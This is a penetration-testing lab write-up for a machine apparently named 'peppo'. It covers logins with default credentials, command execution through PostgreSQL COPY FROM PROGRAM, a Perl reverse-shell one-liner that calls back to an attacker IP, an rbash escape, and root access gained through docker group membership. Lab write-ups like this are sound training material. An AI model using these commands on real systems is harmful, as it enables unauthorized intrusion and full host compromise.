## Initial Foothold

Port scan `192.168.111.60`
```
PORT      STATE SERVICE           VERSION
22/tcp    open  ssh               OpenSSH 7.4p1 Debian 10+deb9u7 (protocol 2.0)
| ssh-hostkey: 
|   2048 75:4c:02:01:fa:1e:9f:cc:e4:7b:52:fe:ba:36:85:a9 (RSA)
|   256 b7:6f:9c:2b:bf:fb:04:62:f4:18:c9:38:f4:3d:6b:2b (ECDSA)
|_  256 98:7f:b6:40:ce:bb:b5:57:d5:d1:3c:65:72:74:87:c3 (ED25519)
|_auth-owners: root
113/tcp   open  ident             FreeBSD identd
|_auth-owners: nobody
5432/tcp  open  postgresql?
8080/tcp  open  http              WEBrick httpd 1.4.2 (Ruby 2.6.6 (2020-03-31))
|_http-server-header: WEBrick/1.4.2 (Ruby/2.6.6/2020-03-31)
|_http-title: Redmine
|_http-favicon: Unknown favicon MD5: D316E1622C58825727E7E4E6C954D289
| http-robots.txt: 4 disallowed entries 
|_/issues/gantt /issues/calendar /activity /search
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
10000/tcp open  snet-sensor-mgmt?
|_auth-owners: eleanor
| fingerprint-strings: 
|   GetRequest: 
|     HTTP/1.1 200 OK
|     Content-Type: text/plain
|     Date: Sun, 13 Dec 2026 04:39:21 GMT
|     Connection: close
|_    Hello World
```
Ports
- 8080 (web) - redmine login with `admin:admin`. Prompt to change password but we have nothing to enter for confirmation field. We can do nothing else. Checked exploitdb but there is no authenticated RCE for redmine. Feroxbuster nothing interesting.
- 10000 (web) - hello world screen
- 5432 (postgresql) - We login with `postgres:postgres`. We check the database but we got no tables and only schemas that are uninteresting.
```
psql -h 192.168.111.60 -p 5432 -U postgres 
Password for user postgres:postgres

postgres-# \l
List of databases
   Name    |  Owner   | Encoding | Locale Provider |  Collate   |   Ctype    | Locale | ICU Rules |   Access privileges   
-----------+----------+----------+-----------------+------------+------------+--------+-----------+-----------------------
 postgres  | postgres | UTF8     | libc            | en_US.utf8 | en_US.utf8 |        |           | 
 template0 | postgres | UTF8     | libc            | en_US.utf8 | en_US.utf8 |        |           | =c/postgres          +
           |          |          |                 |            |            |        |           | postgres=CTc/postgres
 template1 | postgres | UTF8     | libc            | en_US.utf8 | en_US.utf8 |        |           | =c/postgres          +
           |          |          |                 |            |            |        |           | postgres=CTc/postgres
(3 rows)


postgres=# \c template1
psql (18.4 (Debian 18.4-1), server 12.3 (Debian 12.3-1.pgdg100+1))
You are now connected to database "template1" as user "postgres".
template1=# \dt *.*
template1=# \dt
Did not find any tables.
```

We checked if we are a superuser and we are. We use perl reverse shell as there is no other options
```
SELECT current_setting('is_superuser');

DROP TABLE IF EXISTS cmd_exec;
CREATE TABLE cmd_exec(cmd_output text);
COPY cmd_exec FROM PROGRAM 'id';
SELECT * FROM cmd_exec;
DROP TABLE IF EXISTS cmd_exec;

template1=# DROP TABLE IF EXISTS cmd_exec;
CREATE TABLE cmd_exec(output text);
COPY cmd_exec FROM PROGRAM 'which perl python python3 nc bash sh socat; true';
SELECT * FROM cmd_exec;
DROP TABLE
CREATE TABLE
COPY 3
    output     
---------------
 /usr/bin/perl
 /bin/bash
 /bin/sh
(3 rows)

DROP TABLE IF EXISTS files;
CREATE TABLE files(output text);
COPY files FROM PROGRAM 'perl -MIO -e ''$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,"192.168.45.161:10000");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;''';
```

We realised that we get a pretty bad shell because the target machine has no python.
```
┌──(kali㉿kali)-[~/offsec/peppo]
└─$ penelope -p 10000                        
[+] Listening for reverse shells on 0.0.0.0:10000 -> 127.0.0.1 • 10.0.2.130 • 172.18.0.1 • 172.17.0.1 • 192.168.45.161
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
[+] [New Reverse Shell] => 326cfee15738 192.168.111.60 Linux-x86_64 👤 postgres(999) 😍️ Session ID <1>
[-] Cannot deploy agent with remote Python. Select an action below:

  1) Upload https://github.com/astral-sh/python-build-standalone/releases/download/20260610/cpython-3.13.14+20260610-x86_64-unknown-linux-musl-install_only_stripped.tar.gz                                                                                                                                             
  2) Upload local Standalone Python binary                                                                                                                  
  3) Specify remote Standalone Python binary path                                                                                                           
  4) None of the above                                                                                                                                      
[?] Select action: 1
[•] ⤓ Downloading URL: https://github.com/astral-sh/python-build-standalone/releases/download/20260610/cpython-3.13.14+20260610-x86_64-unknown-linux-musl-install_only_stripped.tar.gz                                                                                                                                  
 ⤷ [########################################] 100% (26.4 MBytes/26.4 MBytes) | 8.6 MBytes/s | Elapsed 0:00:03
[•] ⇥ Uploading to /var/tmp
 ⤷ [########################################] 100% (35.0 MBytes/35.0 MBytes) | 600.0 KBytes/s | Elapsed 0:01:00
[-] 
[-] Cannot deploy agent...
[+] Readline support enabled
[+] Interacting with session [1] • Readline • Menu key Ctrl-D ⇐
[+] Session log: /home/kali/.penelope/sessions/326cfee15738~192.168.111.60-Linux-x86_64/2026_12_13-00_18_00-903-postgres(999).log
────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
whoami
postgres
which perl python python3 nc bash sh socat
/usr/bin/perl
/bin/bash
/bin/sh
```

Obtain a tty with `script`
```
which script  
/usr/bin/script
script -qc /bin/bash /dev/null
postgres@326cfee15738:~/data$ 
```
Seems like this is a rabbit hole as we are stuck in the docker container and cannot escape anymore.

Since port113 ident service is open, we can try to enumerate users.
```
┌──(kali㉿kali)-[~/offsec/peppo]
└─$ ident-user-enum 192.168.111.60 22 113 5432 8080 10000
ident-user-enum v1.0 ( http://pentestmonkey.net/tools/ident-user-enum )

192.168.111.60:22       root
192.168.111.60:113      nobody
192.168.111.60:5432     <unknown>
192.168.111.60:8080     <unknown>
192.168.111.60:10000    eleanor
```

We login to ssh with `eleanor:eleanor`
```
┌──(kali㉿kali)-[~/offsec/peppo]
└─$ ssh eleanor@192.168.111.60      
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
eleanor@192.168.111.60's password: eleanor
```

We find ourselves in a restricted shell rbash. So we run the below commands to bypass.
Other methods: https://www.hackingarticles.in/multiple-methods-to-bypass-restricted-shell/
```
ed
! '/bin/sh'

$ /usr/bin/python -c 'import pty; pty.spawn("/bin/bash")'
```

Sadly we can only do commands with their full path.
```
eleanor@peppo:~$ /bin/cat local.txt 
6900cce74e5e8e4942533602ee61c74f
```

## Privesc
- `sudo -l` - nothing
- Check SUID - nothing 
- Check capabilities - nothing
```
eleanor@peppo:~$ /usr/bin/id
uid=1000(eleanor) gid=1000(eleanor) groups=1000(eleanor),24(cdrom),25(floppy),29(audio),30(dip),44(video),46(plugdev),108(netdev),999(docker)
```

Eleanor is part of the docker group. Enumerate docker images 
```
eleanor@peppo:~$ /usr/bin/docker images
REPOSITORY          TAG                 IMAGE ID            CREATED             SIZE
redmine             latest              0c8429c66e07        6 years ago         542MB
postgres            latest              adf2b126dda8        6 years ago         313MB
```

Run docker command for unprivileged. https://gtfobins.org/gtfobins/docker/#shell
```
eleanor@peppo:~$ /usr/bin/docker run -v /:/mnt --rm -it redmine chroot /mnt sh
# whoami
root
```

